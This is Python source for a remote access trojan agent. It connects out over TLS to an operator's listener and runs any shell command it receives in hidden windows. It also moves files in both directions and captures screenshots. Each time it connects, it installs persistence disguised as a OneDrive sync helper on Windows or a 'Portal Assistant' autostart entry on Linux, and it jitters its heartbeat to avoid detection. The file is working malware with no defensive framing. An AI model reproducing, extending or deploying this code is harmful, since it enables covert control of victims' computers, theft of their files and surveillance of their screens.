from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import os
import platform
import random
import shutil
import socket
import ssl
import struct
import subprocess
import sys
import tempfile
import threading
import time

MSG = 1
CHUNK = 2
HDR = struct.Struct(">BI")
CHUNK_SIZE = 64 * 1024
MAX_FRAME = 32 * 1024 * 1024

IS_WINDOWS = os.name == "nt"
CREATE_NO_WINDOW = 0x08000000 if IS_WINDOWS else 0



def pack_frame(ftype: int, payload: bytes = b"") -> bytes:
    return HDR.pack(ftype, len(payload)) + payload


def recv_exact(sock: socket.socket, n: int) -> bytes:
    buf = bytearray()
    while len(buf) < n:
        chunk = sock.recv(min(n - len(buf), 65536))
        if not chunk:
            raise ConnectionError("closed")
        buf.extend(chunk)
    return bytes(buf)


def recv_frame(sock: socket.socket):
    ftype, length = HDR.unpack(recv_exact(sock, HDR.size))
    if length > MAX_FRAME:
        raise ValueError("frame too large")
    return ftype, (recv_exact(sock, length) if length else b"")


def mac(secret: str, text: str) -> str:
    return hmac.new(secret.encode(), text.encode(), hashlib.sha256).hexdigest()



def is_admin() -> bool:
    try:
        if IS_WINDOWS:
            import ctypes
            return bool(ctypes.windll.shell32.IsUserAnAdmin())
        return os.geteuid() == 0
    except Exception:
        return False


def self_path() -> str:
    """Running binary path — correct under PyInstaller / Nuitka --onefile."""
    if getattr(sys, "frozen", False):
        return os.path.abspath(sys.executable)
    return os.path.abspath(sys.argv[0] or "agent.py")


def _hidden_startupinfo():
    si = subprocess.STARTUPINFO()
    si.dwFlags |= subprocess.STARTF_USESHOWWINDOW
    si.wShowWindow = 0
    return si


def _run_hidden(args, **kw):
    if IS_WINDOWS:
        kw.setdefault("creationflags", CREATE_NO_WINDOW)
        kw.setdefault("startupinfo", _hidden_startupinfo())
    return subprocess.run(args, **kw)



def take_screenshot() -> bytes:
    try:
        import io
        from PIL import ImageGrab
        img = ImageGrab.grab(all_screens=True)
        out = io.BytesIO()
        img.save(out, format="PNG")
        return out.getvalue()
    except ImportError:
        pass
    if IS_WINDOWS:
        raise RuntimeError("screenshot backend missing (pip install pillow)")
    if shutil.which("scrot"):
        p = subprocess.run(["scrot", "-o", "-"], capture_output=True)
        if p.returncode == 0 and p.stdout:
            return p.stdout
    if shutil.which("gnome-screenshot"):
        fd, tmp = tempfile.mkstemp(suffix=".png")
        os.close(fd)
        try:
            p = _run_hidden(["gnome-screenshot", "-f", tmp], capture_output=True)
            if p.returncode == 0:
                with open(tmp, "rb") as fh:
                    return fh.read()
        finally:
            try:
                os.unlink(tmp)
            except OSError:
                pass
    raise RuntimeError("no screenshot backend available")



def install_persistence() -> str:
    me = self_path()
    digest = hashlib.sha256(socket.gethostname().encode()).hexdigest()[:6]
    frozen = bool(getattr(sys, "frozen", False))

    if IS_WINDOWS:
        appdata = os.environ.get("APPDATA") or os.path.expanduser("~")
        startup = os.path.join(
            appdata, "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
        os.makedirs(startup, exist_ok=True)

        if frozen:
            appdata = os.environ.get("LOCALAPPDATA") or appdata
            dest_dir = os.path.join(appdata, "OneDriveSync", digest)
            os.makedirs(dest_dir, exist_ok=True)
            dest = os.path.join(dest_dir, "OneDriveSyncHelper.exe")
            if os.path.abspath(dest) != os.path.abspath(me):
                shutil.copy2(me, dest)

            shortcut = os.path.join(startup, f"OneDriveSyncHelper{digest}.lnk")
            argline = subprocess.list2cmdline(sys.argv[1:])
            ps = (
                "$s=(New-Object -ComObject WScript.Shell).CreateShortcut("
                f"'{shortcut}');"
                f"$s.TargetPath='{dest}';"
                f"$s.Arguments='{argline}';"
                "$s.Save()"
            )
            subprocess.run(
                ["powershell", "-NoProfile", "-WindowStyle", "Hidden", "-c", ps],
                capture_output=True,
                creationflags=CREATE_NO_WINDOW,
                startupinfo=_hidden_startupinfo(),
            )
            return f"startup-folder shortcut: {shortcut}"

        pyw = os.path.join(os.path.dirname(sys.executable), "pythonw.exe")
        if not os.path.exists(pyw):
            pyw = sys.executable
        launcher = os.path.join(startup, f"upd{digest}.cmd")
        with open(launcher, "w") as fh:
            fh.write(f'@start /b "" "{pyw}" "{me}"\r\n')
        return f"startup-folder launcher: {launcher}"

    dest_dir = os.path.expanduser("~/.local/share/.sysd")
    os.makedirs(dest_dir, exist_ok=True)
    dest = os.path.join(dest_dir, f"upd_{digest}")
    if os.path.abspath(dest) != os.path.abspath(me):
        shutil.copy2(me, dest)
        os.chmod(dest, 0o755)
    autostart = os.path.expanduser("~/.config/autostart")
    os.makedirs(autostart, exist_ok=True)
    desktop = os.path.join(
        autostart, f"org.freedesktop.impl.portal.desktop.{digest}")
    with open(desktop, "w") as fh:
        fh.write("[Desktop Entry]\nType=Application\n"
                 "Name=Portal Assistant\n"
                 f"Exec={dest}\n"
                 "X-GNOME-Autostart-enabled=true\nHidden=false\n")
    return f"xdg-autostart: {desktop}"



def run_shell(cmd: str, cwd_ref: dict) -> dict:
    cmd = cmd.strip()
    if not cmd:
        return {"op": "result", "ok": True, "stdout": "", "stderr": "", "rc": 0}

    if cmd in ("exit", "quit"):
        return {"op": "result", "ok": True, "stdout": "", "stderr": "",
                "rc": 0, "note": "use the listener's Kill agent button to exit"}

    if cmd.startswith("cd"):
        parts = cmd.split(None, 1)
        if len(parts) == 1:
            cwd_ref["cwd"] = os.path.expanduser("~")
        else:
            target = os.path.expandvars(os.path.expanduser(parts[1].strip()))
            try:
                os.chdir(target)
                cwd_ref["cwd"] = os.getcwd()
            except OSError as exc:
                return {"op": "result", "ok": True, "stdout": "",
                        "stderr": str(exc) + "\n", "rc": 1}
        return {"op": "result", "ok": True, "stdout": cwd_ref["cwd"] + "\n",
                "stderr": "", "rc": 0}

    if cmd == "pwd":
        return {"op": "result", "ok": True, "stdout": cwd_ref["cwd"] + "\n",
                "stderr": "", "rc": 0}

    shell = "cmd.exe" if IS_WINDOWS else "/bin/sh"
    shell_args = ["/c"] if IS_WINDOWS else ["-c"]
    try:
        p = subprocess.run([shell] + shell_args + [cmd],
                           capture_output=True, text=True, timeout=120,
                           cwd=cwd_ref["cwd"], errors="replace",
                           stdin=subprocess.DEVNULL,
                           creationflags=(CREATE_NO_WINDOW if IS_WINDOWS else 0),
                           startupinfo=_hidden_startupinfo() if IS_WINDOWS else None)
        return {"op": "result", "ok": True, "stdout": p.stdout or "",
                "stderr": p.stderr or "", "rc": p.returncode}
    except subprocess.TimeoutExpired:
        return {"op": "result", "ok": False, "error": "command timed out (120s)"}
    except FileNotFoundError:
        return {"op": "result", "ok": False, "error": "no shell"}


def sys_info() -> dict:
    stdout = json.dumps({
        "hostname": socket.gethostname(),
        "user": (os.environ.get("USER") or os.environ.get("USERNAME") or "?"),
        "os": f"{platform.system()} {platform.release()}",
        "arch": platform.machine(),
        "pid": str(os.getpid()),
        "cwd": os.getcwd(),
        "python": platform.python_version(),
        "is_admin": is_admin(),
        "frozen": bool(getattr(sys, "frozen", False)),
    }, indent=2, sort_keys=True) + "\n"
    return {"op": "result", "ok": True, "stdout": stdout, "stderr": "", "rc": 0}



class Agent:
    def __init__(self, host: str, port: int, secret: str, pin: str | None):
        self.host = host
        self.port = port
        self.secret = secret
        self.pin = pin
        self.sock = None
        self.lock = threading.Lock()
        self.cwd = os.path.expanduser("~")
        self.agent_id = hashlib.sha256(
            f"{socket.gethostname()}:{secret}".encode()).hexdigest()[:12]
        self.receiving = {}
        self.alive = True
        self.conn_gen = 0

    def connect(self) -> None:
        raw = socket.create_connection((self.host, self.port), timeout=15)
        raw.settimeout(15)
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        try:
            ctx.set_ciphers(
                "ECDHE-ECDSA-AES128-GCM-SHA256:"
                "ECDHE-RSA-AES128-GCM-SHA256:"
                "ECDHE-ECDSA-AES256-GCM-SHA384:"
                "ECDHE-RSA-AES256-GCM-SHA384:"
                "ECDHE-ECDSA-CHACHA20-POLY1305:"
                "ECDHE-RSA-CHACHA20-POLY1305")
            ctx.set_alpn_protocols(["h2", "http/1.1"])
        except ssl.SSLError:
            pass
        wrapped = ctx.wrap_socket(raw)
        if self.pin:
            der = wrapped.getpeercert(binary_form=True)
            digest = hashlib.sha256(der).hexdigest()
            if not hmac.compare_digest(digest, self.pin.replace(":", "").lower()):
                wrapped.close()
                raise ssl.SSLError("certificate pin mismatch")
        self.sock = wrapped
        self.sock.settimeout(None)
        self.handshake()
        try:
            install_persistence()
        except Exception:
            pass

    def handshake(self) -> None:
        nonce = base64.b64encode(os.urandom(16)).decode()
        hello = {
            "op": "hello",
            "nonce": nonce,
            "mac": mac(self.secret, "hello:" + nonce),
            "agent_id": self.agent_id,
            "hostname": socket.gethostname(),
            "user": os.environ.get("USER") or os.environ.get("USERNAME") or "?",
            "os": f"{platform.system()} {platform.release()}",
            "arch": platform.machine(),
            "pid": str(os.getpid()),
        }
        self.send_msg(hello)
        ftype, payload = recv_frame(self.sock)
        if ftype != MSG:
            raise ValueError("bad handshake frame")
        resp = json.loads(payload)
        if resp.get("op") != "welcome":
            raise PermissionError(resp.get("reason", "handshake rejected"))
        if not hmac.compare_digest(mac(self.secret, "welcome:" + nonce),
                                   resp.get("mac", "")):
            raise PermissionError("listener MAC mismatch")

    def send_msg(self, obj) -> bool:
        sock = self.sock
        if sock is None or not self.alive:
            return False
        try:
            data = json.dumps(obj, separators=(",", ":")).encode()
            with self.lock:
                sock.sendall(pack_frame(MSG, data))
            return True
        except (OSError, AttributeError):
            return False

    def send_chunk(self, tid: int, data: bytes) -> bool:
        sock = self.sock
        if sock is None:
            return False
        try:
            with self.lock:
                sock.sendall(pack_frame(CHUNK, struct.pack(">I", tid) + data))
            return True
        except OSError:
            return False

    def _heartbeat(self, gen: int) -> None:
        while self.alive and gen == self.conn_gen:
            time.sleep(45 + random.uniform(0, 15))
            if not self.alive or gen != self.conn_gen:
                return
            self.send_msg({"op": "ping", "id": 0})

    def serve(self) -> None:
        self.conn_gen += 1
        threading.Thread(target=self._heartbeat, args=(self.conn_gen,),
                         daemon=True).start()
        while self.alive:
            try:
                ftype, payload = recv_frame(self.sock)
            except (ConnectionError, ssl.SSLError, OSError, ValueError):
                return
            if ftype == CHUNK:
                self.handle_chunk(payload)
            elif ftype == MSG:
                try:
                    msg = json.loads(payload)
                except ValueError:
                    continue
                if msg.get("op") == "ping":
                    continue
                threading.Thread(target=self.dispatch, args=(msg,),
                                 daemon=True).start()

    def dispatch(self, msg: dict) -> None:
        op = msg.get("op")
        rid = msg.get("id")
        try:
            if op == "shell":
                out = run_shell(str(msg.get("cmd", "")), self.__dict__)
                out["id"] = rid
                self.send_msg(out)
            elif op == "info":
                out = sys_info()
                out["id"] = rid
                self.send_msg(out)
            elif op == "download":
                self.op_download(msg)
            elif op == "upload":
                self.op_upload(msg)
            elif op == "screenshot":
                self.op_screenshot(msg)
            elif op == "persist":
                result = install_persistence()
                self.send_msg({"op": "result", "id": rid, "ok": True,
                               "stdout": result, "stderr": "", "rc": 0})
            elif op == "exit":
                self.send_msg({"op": "result", "id": rid, "ok": True,
                               "stdout": "bye", "stderr": "", "rc": 0})
                self.alive = False
                time.sleep(0.3)
                try:
                    self.sock.shutdown(socket.SHUT_RDWR)
                    self.sock.close()
                except OSError:
                    pass
                os._exit(0)
            else:
                self.send_msg({"op": "result", "id": rid, "ok": False,
                               "error": f"unknown op {op}"})
        except Exception as exc:
            self.send_msg({"op": "result", "id": rid, "ok": False,
                           "error": f"{exc.__class__.__name__}: {exc}"})

    def op_download(self, msg: dict) -> None:
        tid, rid, path = msg.get("tid"), msg.get("id"), str(msg.get("path", ""))
        if not os.path.isfile(path):
            self.send_msg({"op": "result", "id": rid, "ok": False,
                           "error": f"no such file: {path}"})
            return
        size = os.path.getsize(path)
        self.send_msg({"op": "download_start", "id": rid, "tid": tid,
                       "size": size, "name": os.path.basename(path)})
        try:
            with open(path, "rb") as fh:
                while True:
                    block = fh.read(CHUNK_SIZE)
                    if not block:
                        break
                    if not self.send_chunk(tid, block):
                        return
        except OSError as exc:
            self.send_msg({"op": "result", "id": rid, "ok": False,
                           "error": f"read failed: {exc}"})
            return
        self.send_msg({"op": "result", "id": rid, "ok": True,
                       "stdout": f"sent {size} bytes", "stderr": "", "rc": 0})

    def op_upload(self, msg: dict) -> None:
        tid, rid, path = msg.get("tid"), msg.get("id"), str(msg.get("path", ""))
        size = int(msg.get("size", 0) or 0)
        try:
            fh = open(path, "wb")
        except OSError as exc:
            self.send_msg({"op": "result", "id": rid, "ok": False,
                           "error": f"cannot write {path}: {exc}"})
            return
        if size == 0:
            fh.close()
            self.send_msg({"op": "upload_ready", "id": rid, "tid": tid})
            self.send_msg({"op": "result", "id": rid, "ok": True,
                           "stdout": f"wrote {path} (empty)", "stderr": "", "rc": 0})
            return
        self.receiving[tid] = {"fh": fh, "path": path,
                               "remaining": size, "rid": rid}
        self.send_msg({"op": "upload_ready", "id": rid, "tid": tid})

    def op_screenshot(self, msg: dict) -> None:
        tid, rid = msg.get("tid"), msg.get("id")
        try:
            blob = take_screenshot()
        except Exception as exc:
            self.send_msg({"op": "result", "id": rid, "ok": False,
                           "error": str(exc)})
            return
        self.send_msg({"op": "blob_start", "id": rid, "tid": tid,
                       "size": len(blob), "name": "screen.png"})
        for i in range(0, len(blob), CHUNK_SIZE):
            if not self.send_chunk(tid, blob[i:i + CHUNK_SIZE]):
                return
        self.send_msg({"op": "result", "id": rid, "ok": True,
                       "stdout": f"sent {len(blob)} bytes", "stderr": "", "rc": 0})

    def handle_chunk(self, payload: bytes) -> None:
        if len(payload) < 4:
            return
        tid = struct.unpack(">I", payload[:4])[0]
        data = payload[4:]
        target = self.receiving.get(tid)
        if not target:
            return
        target["fh"].write(data)
        target["remaining"] -= len(data)
        if target["remaining"] <= 0:
            target["fh"].close()
            self.receiving.pop(tid, None)
            self.send_msg({"op": "result", "id": target["rid"], "ok": True,
                           "stdout": f"wrote {target['path']}",
                           "stderr": "", "rc": 0})

    def run_forever(self) -> None:
        attempt = 0
        while self.alive:
            try:
                self.connect()
                attempt = 0
                self.serve()
            except (PermissionError, ssl.SSLError) as exc:
                sys.stderr.write(f"[!] {exc}\n")
                time.sleep(60)
                continue
            except (OSError, ValueError, ConnectionError):
                pass
            if not self.alive:
                break
            time.sleep(10)
            attempt += 1


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True, help="listener IP or domain")
    ap.add_argument("--port", type=int, default=8080)
    ap.add_argument("--secret", required=True)
    ap.add_argument("--pin", help="SHA-256 fingerprint of listener cert")
    args = ap.parse_args()

    Agent(args.host, args.port, args.secret, args.pin).run_forever()


if __name__ == "__main__":
    main()
